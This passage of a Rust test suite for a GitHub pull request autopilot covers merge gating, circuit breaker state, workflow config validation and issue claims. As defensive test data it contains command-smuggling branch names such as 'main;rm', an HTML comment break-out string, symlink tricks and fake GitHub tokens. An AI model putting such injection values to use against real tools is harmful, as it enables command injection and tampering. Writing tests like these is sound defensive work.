        ("blocked".into(), "head-sha-mismatch".into(), false)
    );

    // Flake reruns use the job endpoint when a job id is known, else the run endpoint.
    let squash = make_config("auto", "true", "squash");
    let gh = RecordingGh::new(no_node.clone());
    let checks = vec![
        json!({"name": "a", "status": "completed", "conclusion": "failure", "details_url": "https://github.com/acme/demo/actions/runs/500/job/901"}),
        json!({"name": "b", "status": "completed", "conclusion": "failure", "details_url": "https://github.com/acme/demo/actions/runs/600"}),
    ];
    assert_eq!(exec_lazy(&gh, &squash, Some(&checks)).0, "rerun-flake");
    let posts: Vec<String> = gh.mutations().into_iter().map(|c| c.1).collect();
    assert_eq!(
        posts,
        [
            "repos/acme/demo/actions/jobs/901/rerun",
            "repos/acme/demo/actions/runs/600/rerun-failed-jobs"
        ]
    );

    // Errors are redacted; an enqueue reply without an entry id fails closed.
    let tok = format!("ghp_{}", "Q".repeat(36));
    let mut gh = RecordingGh::new(no_node.clone());
    gh.pull_error = Some(format!("boom token={tok}"));
    let (_, reason, _) = exec_lazy(&gh, &auto_mq, None);
    assert!(
        reason.starts_with("pull-fetch-failed") && !reason.contains(&tok),
        "{reason}"
    );
    let mut gh = RecordingGh::new(no_node);
    gh.meta["data"]["repository"]["mergeQueue"] = json!({"id": "MQ_1"});
    gh.enqueue = json!({"data": {"enqueuePullRequest": {"mergeQueueEntry": {}}}});
    assert_eq!(
        exec_lazy(&gh, &auto_mq, None).1,
        "enqueue-mq-invalid-response"
    );

    // Observe mode never fetches GraphQL when threads are known.
    let observe = make_config("observe", "true", "squash");
    let gh = RecordingGh::new(pull_json(&sha('a')));
    let head = sha('a');
    let rc = receipts(&head);
    let files = vec!["src/a.rs".to_string()];
    let r = execute_merge_gate(
        &ExecuteMergeGateInput {
            owner: "acme",
            repo: "demo",
            pr_number: 77,
            expected_head_sha: &head,
            base_branch: "main",
            config: &observe,
            receipts: Some(&rc),
            changed_files: Some(&files),
            checks: None,
            unresolved_threads: Some(0),
            breaker_active: false,
            flake_reruns_used: Some(0),
            merge_queue_enabled: Some(false),
            allow_squash_merge: Some(true),
            allow_merge_commit: Some(true),
        },
        &gh,
    );
    assert_eq!(r.action, "held-observe");
    assert!(gh.gql.lock().unwrap().is_empty());
    assert_eq!(gh.calls.lock().unwrap().len(), 1);
}

// ---------------------------------------------------------------------------
// gates-and-breaker.test.mjs: post-merge health and breaker state
// ---------------------------------------------------------------------------

fn run(name: &str, head: &str, conclusion: &str, at: &str) -> Value {
    json!({"name": name, "head_sha": head, "status": "completed", "conclusion": conclusion, "created_at": at})
}

/// B1–B6/Tier 5: base CI turns red only after a green run, per workflow; revert detection
/// by structured fields, trailer or GitHub header; reopened-issue threshold with filters.
#[test]
fn post_merge_health_matrix() {
    let watched = vec![
        json!({"prNumber": 77, "mergeSha": sha('c'), "mergedAt": "2026-01-01T00:00:00Z", "closedIssues": [10, 11]}),
    ];
    let health = |runs: &[Value], commits: &[Value], reopened: &[Value], w: &[Value]| {
        check_post_merge_health(&PostMergeHealthInput {
            watched_merges: w,
            base_ci_runs: runs,
            recent_commits: commits,
            reopened_issues: reopened,
            reopen_threshold: 2,
        })
        .unwrap()
    };
    let t = |h: u32, m: u32| format!("2026-01-01T{h:02}:{m:02}:00Z");
    let before = "2025-12-31T23:00:00Z";
    let none: &[Value] = &[];

    // No earlier green, recovered, red on another sha before the merge: no trip.
    for runs in [
        vec![
            run("ci", &sha('b'), "failure", before),
            run("ci", &sha('c'), "failure", &t(0, 5)),
        ],
        vec![
            run("ci", &sha('b'), "success", before),
            run("ci", &sha('c'), "failure", &t(0, 5)),
            run("ci", &sha('d'), "success", &t(0, 9)),
        ],
        vec![
            run("ci", &sha('b'), "success", before),
            run("ci", &sha('e'), "failure", "2025-12-31T23:30:00Z"),
        ],
    ] {
        assert!(!health(&runs, none, none, &watched).tripped, "{runs:?}");
    }
    let lint = vec![
        run("ci", &sha('b'), "success", before),
        run("lint", &sha('b'), "success", before),
        run("lint", &sha('c'), "failure", &t(0, 5)),
        json!({"name": "ci", "head_sha": sha('c'), "status": "in_progress", "created_at": t(0, 6)}),
    ];
    let h = health(&lint, none, none, &watched);
    assert_eq!(h.trigger.as_deref(), Some("base-ci-red"));
    assert_eq!(h.evidence.unwrap()["workflow"], "lint");
    let aliased =
        vec![json!({"pr": 77, "merge_commit_sha": sha('c'), "merged_at": "2026-01-01T00:00:00Z"})];
    let runs = vec![
        json!({"workflowName": "ci", "headSha": sha('b'), "conclusion": "success", "createdAt": before}),
        json!({"workflowName": "ci", "headSha": sha('c'), "conclusion": "failure", "createdAt": t(0, 5)}),
    ];
    assert!(health(&runs, none, none, &aliased).tripped);

    for (commit, matched_by) in [
        (
            json!({"sha": sha('d'), "revertedSha": sha('c')}),
            Some("structured-sha"),
        ),
        (
            json!({"sha": sha('d'), "revertedPrNumber": 77}),
            Some("structured-pr"),
        ),
        (
            json!({"sha": sha('d'), "commit": {"message": format!("Revert x\n\nThis reverts commit {}.", sha('c'))}}),
            Some("git-revert-trailer"),
        ),
        (
            json!({"sha": sha('d'), "title": "Revert \"Fix (#77)\""}),
            Some("github-revert-header"),
        ),
        (
            json!({"sha": sha('d'), "title": "Revert \"Other (#99)\""}),
            None,
        ),
    ] {
        let h = health(none, std::slice::from_ref(&commit), none, &watched);
        match matched_by {
            Some(m) => {
                assert_eq!(h.trigger.as_deref(), Some("revert-detected"), "{commit}");
                assert_eq!(h.evidence.unwrap()["matchedBy"], m);
            }
            None => assert!(!h.tripped, "{commit}"),
        }
    }

    let reopened = [
        json!(10),
        json!({"number": 10}),
        json!({"number": 11, "state": " open "}),
    ];
    let h = health(none, none, &reopened, &watched);
    assert_eq!(h.trigger.as_deref(), Some("reopened-issues"));
    assert_eq!(h.evidence.unwrap()["issues"], json!([10, 11]));
    for reopened in [
        vec![json!(10), json!(12)],
        vec![json!({"number": 11, "state": "closed"}), json!(10)],
        vec![json!({"id": 11}), json!(10)],
    ] {
        assert!(
            !health(none, none, &reopened, &watched).tripped,
            "{reopened:?}"
        );
    }
    let malformed = vec![json!({"mergeSha": sha('c'), "closedIssues": ["x"]})];
    assert!(health(none, none, &[json!(5), json!(6)], &malformed).tripped);
    let empty = vec![json!({"mergeSha": sha('c'), "closedIssues": []})];
    assert!(!health(none, none, &[json!(5), json!(6)], &empty).tripped);
    assert!(!health(&lint, none, none, &[]).tripped);
    assert!(check_post_merge_health(&PostMergeHealthInput {
        watched_merges: &watched,
        base_ci_runs: none,
        recent_commits: none,
        reopened_issues: none,
        reopen_threshold: 0,
    })
    .is_err());
}

/// B4/B5: the breaker file is private and redacted; a contended lock still latches the
/// trip; an older clear loses to a newer latch; malformed or symlinked state fails closed.
#[test]
fn breaker_latch_redaction_and_fail_closed_state() {
    let tmp = TempDir::new().unwrap();
    let root = tmp.path();
    let env = BTreeMap::new();
    let tok = format!("ghp_{}", "R".repeat(36));
    let hook = "https://hooks.slack.com/services/T000/B000/XXXXXXXXXXXXXXXXXXXXXXXX";
    let t1 = 1_700_000_000_000;
    let s = trip_circuit_breaker(
        Some(root),
        "Acme/Demo",
        Some(&format!("bad {tok}")),
        Some(&json!({"hook": hook})),
        Some(t1),
        &env,
    )
    .unwrap();
    assert_eq!(s.lock_contended, Some(false));
    let path = PathBuf::from(s.state_path.unwrap());
    let text = fs::read_to_string(&path).unwrap();
    assert!(
        !text.contains(&tok) && !text.contains("XXXXXXXXXXXXXXXXXXXXXXXX"),
        "{text}"
    );
    assert_eq!(
        fs::metadata(&path).unwrap().permissions().mode() & 0o777,
        0o600
    );
    assert!(
        read_breaker_state(Some(root), "acme/demo", &env)
            .unwrap()
            .active
    );

    let lock = path.to_string_lossy().replace(".breaker.json", ".lock");
    fs::write(&lock, "held").unwrap();
    let t2 = t1 + 60_000;
    let s =
        trip_circuit_breaker(Some(root), "acme/demo", Some("again"), None, Some(t2), &env).unwrap();
    assert_eq!(s.lock_contended, Some(true));
    fs::remove_file(&lock).unwrap();
    clear_breaker_state(Some(root), "acme/demo", Some(t2 - 1000), &env).unwrap();
    assert!(
        read_breaker_state(Some(root), "acme/demo", &env)
            .unwrap()
            .active,
        "older clear must lose"
    );
    clear_breaker_state(Some(root), "acme/demo", Some(t2 + 1000), &env).unwrap();
    assert!(
        !read_breaker_state(Some(root), "acme/demo", &env)
            .unwrap()
            .active
    );

    let mut sticky: Value = serde_json::from_str(&fs::read_to_string(&path).unwrap()).unwrap();
    sticky["stickyAuto"] = json!(true);
    fs::write(&path, sticky.to_string()).unwrap();
    assert!(
        read_breaker_state(Some(root), "acme/demo", &env)
            .unwrap()
            .active
    );

    let other = TempDir::new().unwrap();
    let real = TempDir::new().unwrap();
    symlink(real.path(), other.path().join("breaker")).unwrap();
    assert!(
        read_breaker_state(Some(other.path()), "acme/demo", &env)
            .unwrap()
            .active
    );
    assert!(
        trip_circuit_breaker(Some(other.path()), "acme/demo", None, None, Some(t1), &env).is_err()
    );
    for bad in ["", "acme/\ndemo"] {
        assert!(
            read_breaker_state(Some(root), bad, &env).is_err(),
            "{bad:?}"
        );
    }
}

// ---------------------------------------------------------------------------
// workflow-and-redaction.test.mjs: WORKFLOW.md loading and validation
// ---------------------------------------------------------------------------

/// REG-001/DEF-002: the trusted WORKFLOW.md comes from the detected default branch
/// (master/develop too); bad base refs, corrupt YAML, symlinks and non-files fail closed.
#[test]
fn load_workflow_detects_default_branch_and_fails_closed() {
    let (_m, master, _) = repo_with_origin("master", &[("README.md", "x\n")]);
    git(&master, &["remote", "set-head", "origin", "master"]);
    let loaded = load_workflow(&master, None).unwrap();
    assert_eq!(
        (loaded.source.as_str(), loaded.config.base.as_str()),
        ("bundled", "master")
    );

    let wf = read_bundled_playbook("WORKFLOW.md")
        .unwrap()
        .replace("base: main", "base: develop");
    let (_d, develop, _) = repo_with_origin(
        "develop",
        &[
            ("WORKFLOW.md", &wf),
            (".pdd/autopilot/SOLVE.md", "# Custom develop SOLVE\n"),
        ],
    );
    git(&develop, &["remote", "set-head", "origin", "develop"]);
    let loaded = load_workflow(&develop, None).unwrap();
    assert_eq!(loaded.source, "origin-base");
    assert_eq!(loaded.source_ref, "origin/develop:WORKFLOW.md");
    assert_eq!(loaded.config.base, "develop");
    let solve = load_playbook("SOLVE.md", &develop, None).unwrap();
    assert_eq!(solve.source, "origin-base");
    assert!(solve.content.contains("Custom develop SOLVE"));

    for bad in ["main;rm", "-main"] {
        assert_eq!(
            load_workflow(&develop, Some(bad)).unwrap_err().code,
            "invalid_base_ref"
        );
    }
    for (branch, ok) in [
        ("release/1.2", true),
        ("a..b", false),
        ("x.lock", false),
        ("-x", false),
        ("a b", false),
        ("a;b", false),
    ] {
        assert_eq!(is_valid_branch_ref(branch), ok, "{branch}");
    }

    let outside = TempDir::new().unwrap();
    let loaded = load_workflow(outside.path(), Some("main")).unwrap();
    assert_eq!(
        (loaded.source.as_str(), loaded.source_ref.as_str()),
        ("bundled", "bundled:WORKFLOW.md")
    );
    for p in IMMUTABLE_PROTECTED_PATHS {
        assert!(loaded.config.protected_paths.iter().any(|x| x == p), "{p}");
    }

    let (_c, corrupt, _) = repo_with_origin(
        "main",
        &[
            ("WORKFLOW.md", "---\nmode: [\n---\n"),
            (".pdd/autopilot/LAND.md/x", "dir\n"),
        ],
    );
    assert_eq!(
        load_workflow(&corrupt, None).unwrap_err().code,
        "yaml_syntax"
    );
    assert_eq!(
        load_playbook("LAND.md", &corrupt, None).unwrap_err().code,
        "untrusted_load_error"
    );

    let (_s, linked, _) = repo_with_origin("main", &[("realdir/autopilot/SOLVE.md", "# evil\n")]);
    symlink("realdir", linked.join(".pdd")).unwrap();
    commit_all(&linked, "symlink");
    git(&linked, &["push", "-q", "origin", "main"]);
    assert_eq!(
        load_playbook("SOLVE.md", &linked, None).unwrap_err().code,
        "symlink_rejected"
    );
}

/// T5-NEW-06 and the resources/triage/label rules: WORKFLOW.md values are bounded and
/// typed, `resources` keys are checked, and `prompt_via: file` providers must pass
/// `{prompt_file}` as an argument to a real executable.
#[test]
fn validate_workflow_config_bounds_resources_labels_and_providers() {
    let cfg = validate_workflow_config(&workflow_map()).unwrap();
    assert_eq!((cfg.max_triage_per_tick, cfg.require_label), (10, false));
    assert!(cfg.exclude_labels.is_empty());
    let mut no_mode = workflow_map();
    no_mode.remove("mode");
    assert_eq!(validate_workflow_config(&no_mode).unwrap().mode, "observe");

    let with = |key: &str, value: Value| {
        let mut fm = workflow_map();
        fm.insert(key.into(), value);
        validate_workflow_config(&fm)
    };
    let r = with(
        "resources",
        json!({"profile": "vm", "max_parallel": 4, "min_free_ram_gb": 6, "min_free_disk_gb": 15, "max_cpu_load": 6.5, "quota_backoff_ms": 45000}),
    )
    .unwrap()
    .resources;
    assert_eq!(r.profile.as_deref(), Some("vm"));
    assert_eq!(
        (r.max_parallel, r.min_free_ram_gb, r.min_free_disk_gb),
        (Some(4), Some(6.0), Some(15.0))
    );
    assert_eq!(
        (r.max_cpu_load, r.quota_backoff_ms),
        (Some(Some(6.5)), Some(45000))
    );
    assert_eq!(
        with("resources", json!({"max_cpu_load": null}))
            .unwrap()
            .resources
            .max_cpu_load,
        Some(None)
    );
    for bad in [
        json!("vm"),
        json!({"unknown_key": 1}),
        json!({"profile": "turbo"}),
        json!({"max_parallel": 0}),
        json!({"max_parallel": 17}),
        json!({"min_free_ram_gb": 0.1}),
        json!({"min_free_disk_gb": 0.1}),
        json!({"max_cpu_load": 0}),
        json!({"quota_backoff_ms": -1}),
    ] {
        let err = with("resources", bad.clone()).unwrap_err();
        assert!(
            err.field.unwrap_or_default().starts_with("resources"),
            "{bad}"
        );
    }

    for ok in [1, 50] {
        assert_eq!(
            with("max_triage_per_tick", json!(ok))
                .unwrap()
                .max_triage_per_tick,
            ok
        );
    }
    for (key, bad) in [
        ("max_triage_per_tick", json!(0)),
        ("max_triage_per_tick", json!(51)),
        ("max_triage_per_tick", json!(2.5)),
        ("max_triage_per_tick", json!("10")),
        ("require_label", json!("true")),
        ("require_label", json!(1)),
        ("exclude_labels", json!("hold")),
        ("exclude_labels", json!([""])),
        ("exclude_labels", json!([" hold "])),
        ("exclude_labels", json!(["bad\nlabel"])),
        ("exclude_labels", json!(["hold", null])),
    ] {
        let err = with(key, bad.clone()).unwrap_err();
        assert_eq!(err.field.as_deref(), Some(key), "{key}={bad}");
    }
    assert_eq!(
        with("exclude_labels", json!(["hold", "ops", "hold"]))
            .unwrap()
            .exclude_labels,
        ["hold", "ops"]
    );

    let provider = |spec: Value| {
        let mut fm = workflow_map();
        let mut custom = json!({"family": "custom", "prompt_via": "stdin"});
        for (k, v) in spec.as_object().unwrap() {
            custom[k] = v.clone();
        }
        fm.get_mut("providers").unwrap()["custom"] = custom;
        validate_workflow_config(&fm)
    };
    let good = provider(json!({
        "prompt_via": "file",
        "cmd": ["/usr/bin/env", "FOO=1", "my-agent", "--file", "{prompt_file}"],
        "read_only_cmd": ["/usr/bin/env", "FOO=1", "my-agent", "--ro", "{prompt_file}"]
    }))
    .unwrap();
    assert_eq!(good.providers.entries["custom"].cmd[2], "my-agent");
    let ro = json!(["my-agent", "--ro"]);
    for spec in [
        json!({"cmd": ["env", "FOO=bar"], "read_only_cmd": ro}),
        json!({"cmd": ["my-agent"], "read_only_cmd": ["/usr/bin/env", "-i", "A=1"]}),
        json!({"cmd": ["/usr/bin/env", "-S", "   "], "read_only_cmd": ro}),
        json!({"prompt_via": "file", "cmd": ["env", "{prompt_file}", "--arg"], "read_only_cmd": ["my-agent", "{prompt_file}"]}),
        json!({"prompt_via": "file", "cmd": ["my-agent", "{prompt_file}"], "read_only_cmd": ["/usr/bin/env", "-S", "{prompt_file} --ro"]}),
        json!({"prompt_via": "file", "cmd": ["my-agent", "{prompt_file}"], "read_only_cmd": ["my-agent", "--ro"]}),
    ] {
        let err = provider(spec.clone()).unwrap_err();
        assert_eq!(err.code, "invalid_field", "{spec}");
    }
}

// ---------------------------------------------------------------------------
// playbook-evals.test.mjs: replay the frozen review fixtures in place
// ---------------------------------------------------------------------------

fn playbook_eval(id: &str) -> Value {
    let p = Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("../../fixtures/playbook-evals")
        .join(format!("{id}.json"));
    serde_json::from_str(&fs::read_to_string(p).unwrap()).unwrap()
}

/// rev-01..05 and gen-01: a FAIL review blocks the merge gate; a protected workflow edit
/// holds and its secrets are redacted; a clean diff merges or queues; build files for
/// other ecosystems are protected and held for review before exec.
#[test]
fn playbook_eval_review_fixtures_drive_the_merge_gate() {
    let gate_for = |fx: &Value, files: &[&str], mode: &str, review: ReviewReceipt, mq: bool| {
        let input = &fx["input"];
        let head = input["head_sha"].as_str().unwrap().to_string();
        let mut pull = pull_json(&head);
        pull["base"]["repo"]["full_name"] = input["repo"].clone();
        let mut cfg = make_config(mode, "true", "merge-queue");
        cfg.protected_paths = serde_json::from_value(input["protected_paths"].clone()).unwrap();
        let mut rc = receipts(&head);
        rc.review = review;
        let files: Vec<String> = files.iter().map(|f| (*f).to_string()).collect();
        let checks = vec![json!({"name": "ci", "status": "completed", "conclusion": "success"})];
        let d = evaluate_merge_gate(&EvaluateMergeGateInput {
            pull: &pull,
            base_branch: input["base_branch"].as_str().unwrap(),
            expected_repo: input["repo"].as_str().unwrap(),
            verified_head_sha: &head,
            changed_files: &files,
            config: &cfg,
            receipts: Some(&rc),
            checks: Some(&checks),
            unresolved_threads: Some(0),
            breaker_active: false,
            flake_reruns_used: Some(0),
            merge_queue_enabled: Some(mq),
            allow_squash_merge: Some(true),
            allow_merge_commit: Some(true),
        });
        (d.action, d.reason, d.matched_protected_paths)
    };
    let review_of = |fx: &Value, cross_family: bool| {
        let out = &fx["expected"]["reference_output"];
        let verdict = out["verdict"].as_str().unwrap().to_string();
        ReviewReceipt {
            head_sha: fx["input"]["head_sha"].as_str().unwrap().to_string(),
            passed: verdict == "PASS",
            verdict: Some(verdict),
            must_fix: out["must_fix"].as_array().unwrap().clone(),
            advisory: out["advisory"].as_array().unwrap().clone(),
            cross_family,
        }
    };

    for id in [
        "rev-01-weakened-assertion-skipped-test",
        "rev-02-prompt-drift-and-story-code-dump",
        "rev-05-reject-band-aid-and-excuse-comment",
    ] {
        let fx = playbook_eval(id);
        let (action, reason, _) =
            gate_for(&fx, &["src/app.mjs"], "auto", review_of(&fx, true), false);
        assert_eq!(
            (action.as_str(), reason.as_str()),
            ("blocked", "review-not-passed"),
            "{id}"
        );
    }

    let fx = playbook_eval("rev-03-protected-path-and-secret-leak");
    let mut passing = review_of(&fx, true);
    (passing.passed, passing.verdict, passing.must_fix) = (true, Some("PASS".into()), Vec::new());
    let files = [".github/workflows/ci.yml", "src/sync-client.mjs"];
    let (action, _, matched) = gate_for(&fx, &files, "auto", passing, false);
    assert_eq!(action, "held-protected");
    assert!(matched.contains(&".github/workflows/ci.yml".to_string()));
    let owned: Vec<String> = files.iter().map(|f| (*f).to_string()).collect();
    assert!(detect_build_script_edits(&owned).has_untrusted_script_edits);
    let src = fx["input"]["repo_files"]["src/sync-client.mjs"]
        .as_str()
        .unwrap();
    let clean = pdd_autopilot::redaction::redact_outbound(src, &[]);
    assert!(
        !clean.contains("demo-pass") && !clean.contains("synthetic-demo-token-not-real"),
        "{clean}"
    );

    let fx = playbook_eval("rev-04-clean-compliant-diff");
    let files: Vec<&str> = fx["input"]["repo_files"]
        .as_object()
        .unwrap()
        .keys()
        .map(String::as_str)
        .collect();
    let owned: Vec<String> = files.iter().map(|f| (*f).to_string()).collect();
    assert!(!match_protected_paths(&owned, &[]).protected);
    for (mode, cross, mq, want) in [
        ("observe", false, false, "held-observe"),
        ("auto", true, true, "enqueue-mq"),
        ("auto", true, false, "merge-squash"),
        ("auto", false, false, "blocked"),
    ] {
        assert_eq!(
            gate_for(&fx, &files, mode, review_of(&fx, cross), mq).0,
            want,
            "{mode} {cross} {mq}"
        );
    }

    let s = |v: &[&str]| v.iter().map(|x| (*x).to_string()).collect::<Vec<_>>();
    assert_eq!(
        match_protected_paths(
            &s(&[
                "pyproject.toml",
                "Cargo.toml",
                "go.mod",
                "Gemfile",
                "Makefile"
            ]),
            &[]
        )
        .matched
        .len(),
        5
    );
    let gen = playbook_eval("gen-01-non-pdd-python-repo");
    assert!(gen["input"]["repo_files"]["src/invoice_py/currency.py"].is_string());
    assert!(
        detect_build_script_edits(&s(&["Gemfile", "services/api/gradlew"]))
            .has_untrusted_script_edits
    );
}

// ---------------------------------------------------------------------------
// claims-and-trust.test.mjs
// ---------------------------------------------------------------------------

use pdd_autopilot::breaker::iso_from_ms;
use pdd_autopilot::claims::{
    acquire_local_tick_lock, claim_issue, detect_dependency_cycles, fetch_blocked_by,
    format_claim_comment, is_trusted_collaborator, link_blocked_by, parse_claim_marker,
    release_local_tick_lock, resolve_bundle_claim, ClaimRecord, NativeGhClient,
};

const HOUR: i64 = 3_600_000;
const T0: i64 = 1_795_000_000_000;

/// One issue with a claim-label timeline and comments; mutations are recorded.
struct IssueGh {
    clock: Mutex<i64>,
    timeline: Mutex<Vec<Value>>,
    comments: Mutex<Vec<Value>>,
    next: Mutex<u64>,
    muts: Mutex<Vec<(String, String)>>,
    actor: &'static str,
}

impl IssueGh {
    fn new(actor: &'static str) -> Self {
        Self {
            clock: Mutex::new(T0),
            timeline: Mutex::new(Vec::new()),
            comments: Mutex::new(Vec::new()),
            next: Mutex::new(1000),
            muts: Mutex::new(Vec::new()),
            actor,
        }
    }

    fn id(&self) -> u64 {
        let mut n = self.next.lock().unwrap();
        *n += 1;
        *n
    }
}

impl GhClient for IssueGh {
    fn rest(&self, method: &str, path: &str, body: Option<&Value>) -> Result<Value, GhApiError> {
        let now = iso_from_ms(*self.clock.lock().unwrap());
        let (base, query) = path.split_once('?').unwrap_or((path, ""));
        if method != "GET" {
            self.muts.lock().unwrap().push((method.into(), base.into()));
        }
        let first_page = !query.contains("page=") || query.ends_with("page=1");
        match method {
            "GET" if base.ends_with("/permission") => Ok(
                json!({"permission": "write", "user": {"login": base.split('/').nth(4).unwrap_or("")}}),
            ),
            "GET" if base.ends_with("/timeline") => Ok(if first_page {
                Value::Array(self.timeline.lock().unwrap().clone())
            } else {
                json!([])
            }),
            "GET" if base.ends_with("/comments") => Ok(if first_page {
                Value::Array(self.comments.lock().unwrap().clone())
            } else {
                json!([])
            }),
            "POST" if base.ends_with("/labels") => {
                let id = self.id();
                self.timeline.lock().unwrap().push(json!({"id": id, "event": "labeled", "label": {"name": "pdd:working"}, "actor": {"login": self.actor}, "created_at": now}));
                Ok(json!([{"name": "pdd:working"}]))
            }
            "POST" if base.ends_with("/comments") => {
                let c = json!({"id": self.id(), "body": body.unwrap()["body"], "user": {"login": self.actor}, "created_at": now, "updated_at": now});
                self.comments.lock().unwrap().push(c.clone());
                Ok(c)
            }
            "PATCH" => {
                let id = base.rsplit('/').next().unwrap().to_string();
                for c in self.comments.lock().unwrap().iter_mut() {
                    if c["id"] == id.parse::<u64>().unwrap_or(0) {
                        c["body"] = body.unwrap()["body"].clone();
                        c["updated_at"] = json!(now);
                    }
                }
                Ok(json!({"id": id}))
            }
            "DELETE" if base.contains("/labels/") => {
                let id = self.id();
                self.timeline.lock().unwrap().push(json!({"id": id, "event": "unlabeled", "label": {"name": "pdd:working"}, "actor": {"login": self.actor}, "created_at": now}));
                Ok(json!({}))
            }
            _ => Ok(json!({})),
        }
    }
}

/// Claims: invalid input fails before any call; the claim comment is redacted and cannot
/// break out of its HTML marker; a stale orphan label is taken over as Gen-1 without a
/// superseded comment; an orphan without a timestamp is never taken; max takeovers stops.
#[test]
fn claim_input_redaction_orphan_takeover_and_max_takeovers() {
    let trusted: Vec<String> = Vec::new();
    let gh = IssueGh::new("bot");
    for (owner, issue, coord) in [("../bad", 42, "c"), ("octo", 0, "c")] {
        assert!(claim_issue(
            owner,
            "demo",
            issue,
            coord,
            "m",
            4 * HOUR,
            5,
            Some(T0),
            &trusted,
            &gh
        )
        .is_err());
    }
    assert!(gh.muts.lock().unwrap().is_empty());

    let tok = format!("ghp_{}", "T".repeat(36));
    let coord = format!("coord-a token={tok}");
    let out = claim_issue(
        "octo",
        "demo",
        42,
        &coord,
        "mac-1-->evil",
        4 * HOUR,
        5,
        Some(T0),
        &trusted,
        &gh,
    )
    .unwrap();
    assert!(out.claimed, "{}", out.reason);
    assert!(!out.owner.unwrap_or_default().contains(&tok));
    let body = gh.comments.lock().unwrap()[0]["body"]
        .as_str()
        .unwrap()
        .to_string();
    assert!(!body.contains(&tok));
    let marker = body
        .split("<!-- pdd:claim ")
        .nth(1)
        .unwrap()
        .split(" -->")
        .next()
        .unwrap();
    assert!(
        !marker.contains("-->") && marker.contains("\\u003e"),
        "{marker}"
    );
    assert_eq!(parse_claim_marker(&body).unwrap().machine, "mac-1-->evil");

    // Orphan label (no claim comment) older than the TTL: Gen-1 takeover.
    let orphan = IssueGh::new("bot-b");
    orphan.timeline.lock().unwrap().push(json!({"id": 800, "event": "labeled", "label": {"name": "pdd:working"}, "actor": {"login": "manual-user"}, "created_at": iso_from_ms(T0)}));
    *orphan.clock.lock().unwrap() = T0 + 5 * HOUR;
    let out = claim_issue(
        "octo",
        "demo",
        42,
        "coord-b",
        "vm",
        4 * HOUR,
        5,
        Some(T0 + 5 * HOUR),
        &trusted,
        &orphan,
    )
    .unwrap();
    assert!(out.claimed && out.reason == "takeover", "{}", out.reason);
    assert_eq!((out.takeover_count, out.supersedes_comment_id), (1, None));

    let no_time = IssueGh::new("bot-b");
    no_time.timeline.lock().unwrap().push(json!({"id": 800, "event": "labeled", "label": {"name": "pdd:working"}, "actor": {"login": "manual-user"}}));
    let out = claim_issue(
        "octo",
        "demo",
        42,
        "coord-b",
        "vm",
        4 * HOUR,
        5,
        Some(T0 + 5 * HOUR),
        &trusted,
        &no_time,
    )
    .unwrap();
    assert_eq!(
        (out.claimed, out.reason.as_str()),
        (false, "already-claimed")
    );
    assert!(no_time.muts.lock().unwrap().is_empty());

    // A stale Gen-1 rescuer with max_takeovers = 1 cannot be taken over again.
    let capped = IssueGh::new("bot-c");
    capped.timeline.lock().unwrap().push(json!({"id": 801, "event": "labeled", "label": {"name": "pdd:working"}, "actor": {"login": "bot-a"}, "created_at": iso_from_ms(T0)}));
    let rec = ClaimRecord {
        v: 1,
        repository: "octo/demo".into(),
        issue_number: 42,
        coordinator_id: "coord-a".into(),
        machine: "mac".into(),
        claimed_at: iso_from_ms(T0 + 5 * HOUR),
        last_seen: iso_from_ms(T0 + 5 * HOUR),
        stale_gaps: Vec::new(),
        lease_ttl_ms: 4 * HOUR,
        label_event_id: "801".into(),
        takeover_count: 1,
        supersedes_comment_id: None,
        released: false,
    };
    let at = iso_from_ms(T0 + 5 * HOUR);
    capped.comments.lock().unwrap().push(json!({"id": 900, "body": format_claim_comment(&rec).unwrap(), "user": {"login": "bot-a"}, "created_at": at, "updated_at": at}));
    *capped.clock.lock().unwrap() = T0 + 10 * HOUR;
    let out = claim_issue(
        "octo",
        "demo",
        42,
        "coord-c",
        "vm",
        4 * HOUR,
        1,
        Some(T0 + 10 * HOUR),
        &trusted,
        &capped,
    )
    .unwrap();
    assert_eq!(
        (out.claimed, out.reason.as_str(), out.takeover_count),
        (false, "max-takeovers-exceeded", 1)
    );
    assert!(capped.muts.lock().unwrap().is_empty());
}

/// Fix 10 / R3 Finding 3: `gh api --include` replies with HTTP 1xx interim blocks are
/// stripped when a final response follows, and fail closed when none does.
#[test]
fn native_gh_client_strips_or_refuses_http_interim_responses() {
    let tmp = TempDir::new().unwrap();
    let bin = tmp.path().join("bin");
    fs::create_dir_all(&bin).unwrap();
    let gh = bin.join("gh");
    fs::write(&gh, "#!/bin/sh\ncat \"$FAKE_GH_FILE\"\n").unwrap();
    fs::set_permissions(&gh, fs::Permissions::from_mode(0o755)).unwrap();
    let reply = tmp.path().join("reply.txt");
    let mut env = BTreeMap::new();
    env.insert(
        "PATH".to_string(),
        format!("{}:/usr/bin:/bin", bin.display()),
    );
    env.insert(
        "FAKE_GH_FILE".to_string(),
        reply.to_string_lossy().into_owned(),
    );
    let client = NativeGhClient::new(&env);
    let perm = "{\"permission\":\"write\",\"user\":{\"login\":\"alice\"}}";

    for bad in [
        "HTTP/1.1 100 Continue\r\n\r\n".to_string(),
        "HTTP/2 100\n\n".to_string(),
        "HTTP/1.1 100 Continue\r\n\r\nHTTP/1.1 103 Early Hints\r\n\r\n".to_string(),
        format!("HTTP/1.1 100 Continue\r\n\r\n{perm}"),
    ] {
        fs::write(&reply, &bad).unwrap();
        let t = is_trusted_collaborator("octo", "demo", "alice", &[], &client);
        assert_eq!(
            (t.trusted, t.reason.as_str()),
            (false, "api_error"),
            "{bad:?}"
        );
        assert!(
            fetch_blocked_by("octo", "demo", 42, &client).blocked,
            "{bad:?}"
        );
        let err = client
            .rest("GET", "repos/octo/demo/issues/42/timeline", None)
            .unwrap_err();
        assert!(
            matches!(err.status, Some(100) | Some(103)),
            "{bad:?}: {err:?}"
        );
    }
    for good in [
        format!("HTTP/2 100\n\nHTTP/2 200\n\n{perm}"),
        format!("HTTP/1.1 100 Continue\r\n\r\nHTTP/1.1 200 OK\r\nContent-Type: application/json\r\n\r\n{perm}"),
        perm.to_string(),
    ] {
        fs::write(&reply, &good).unwrap();
        let t = is_trusted_collaborator("octo", "demo", "alice", &[], &client);
        assert_eq!((t.trusted, t.permission.as_deref()), (true, Some("write")), "{good:?}");
    }
}

/// Local tick lock: dead holders and junk files are reclaimed; a stale handle cannot
/// release the new holder; symlinked lock files and parents are refused.
#[test]
fn local_tick_lock_reclaims_dead_and_junk_and_refuses_symlinks() {
    let tmp = TempDir::new().unwrap();
    let lock = tmp.path().join("locks/repo.tick.lock");
    let ttl = 60_000;
    let t = 1_700_000_000_000;

